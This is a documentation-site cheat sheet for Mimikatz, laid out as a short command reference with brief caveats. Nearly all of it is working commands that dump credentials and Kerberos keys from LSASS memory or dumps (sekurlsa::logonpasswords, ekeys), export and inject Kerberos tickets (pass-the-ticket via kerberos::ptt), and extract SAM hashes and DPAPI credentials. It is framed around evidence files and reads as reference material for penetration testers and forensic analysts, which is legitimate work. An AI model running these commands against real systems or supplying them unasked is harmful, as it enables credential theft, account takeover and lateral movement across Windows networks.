---
title: Mimikatz
description: >-
  Windows credential and Kerberos inspection with Mimikatz modules, offline memory analysis, ticket handling, and prerequisites.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Mimikatz

## Mimikatz — Cheat Sheet

{% hint style="info" %}
**What is Mimikatz?**

Mimikatz exposes Windows authentication material through specialized modules. Live LSASS access needs suitable privileges and may be blocked by protected processes or Credential Guard; offline analysis depends on the dump and Windows build.
{% endhint %}

<details open>

<summary>Console and Privilege Context</summary>

{% code title="Inspect available modules" overflow="wrap" %}
```text
version
help
```
{% endcode %}

Run from an elevated context; a success message does not bypass LSASS protection.

{% code title="Enable debugging privilege" overflow="wrap" %}
```text
privilege::debug
```
{% endcode %}

{% code title="Record console evidence" overflow="wrap" %}
```text
log mimikatz-session.log
```
{% endcode %}

{% code title="Run a short noninteractive sequence" overflow="wrap" %}
```powershell
.\mimikatz.exe "version" "exit"
```
{% endcode %}

</details>

<details open>

<summary>Logon Material</summary>

Passwords are not guaranteed to exist in memory; results depend on providers and system protections.

{% code title="Inspect logon sessions" overflow="wrap" %}
```text
sekurlsa::logonpasswords
```
{% endcode %}

{% code title="Inspect the MSV provider" overflow="wrap" %}
```text
sekurlsa::msv
```
{% endcode %}

{% code title="Inspect Kerberos keys in sessions" overflow="wrap" %}
```text
sekurlsa::ekeys
```
{% endcode %}

Use a dump compatible with the analysis architecture and build.

{% code title="Select an existing LSASS dump" overflow="wrap" %}
```text
sekurlsa::minidump C:\Evidence\lsass.dmp
sekurlsa::logonpasswords
```
{% endcode %}

{% code title="Return to live-process analysis" overflow="wrap" %}
```text
sekurlsa::process
```
{% endcode %}

</details>

<details open>

<summary>Kerberos Ticket Handling</summary>

{% code title="List the current ticket cache" overflow="wrap" %}
```text
kerberos::list
```
{% endcode %}

Writes ticket files into the current directory.

{% code title="Export current cached tickets" overflow="wrap" %}
```text
kerberos::list /export
```
{% endcode %}

{% code title="Inspect tickets across accessible sessions" overflow="wrap" %}
```text
sekurlsa::tickets
```
{% endcode %}

This changes the active authentication context; the ticket must be valid for the intended service.

{% code title="Import a previously obtained ticket" overflow="wrap" %}
```text
kerberos::ptt C:\Evidence\service.kirbi
```
{% endcode %}

Removes current tickets and can interrupt existing authenticated connections.

{% code title="Clear the current Kerberos cache" overflow="wrap" %}
```text
kerberos::purge
```
{% endcode %}

</details>

<details open>

<summary>Offline Registry and Credential Files</summary>

{% code title="Inspect offline SAM and SYSTEM hives" overflow="wrap" %}
```text
lsadump::sam /system:C:\Evidence\SYSTEM /sam:C:\Evidence\SAM
```
{% endcode %}

Decryption requires the matching DPAPI master key or a usable current-user context.

{% code title="Inspect an existing credential file" overflow="wrap" %}
```text
dpapi::cred /in:C:\Evidence\credential.bin
```
{% endcode %}

</details>
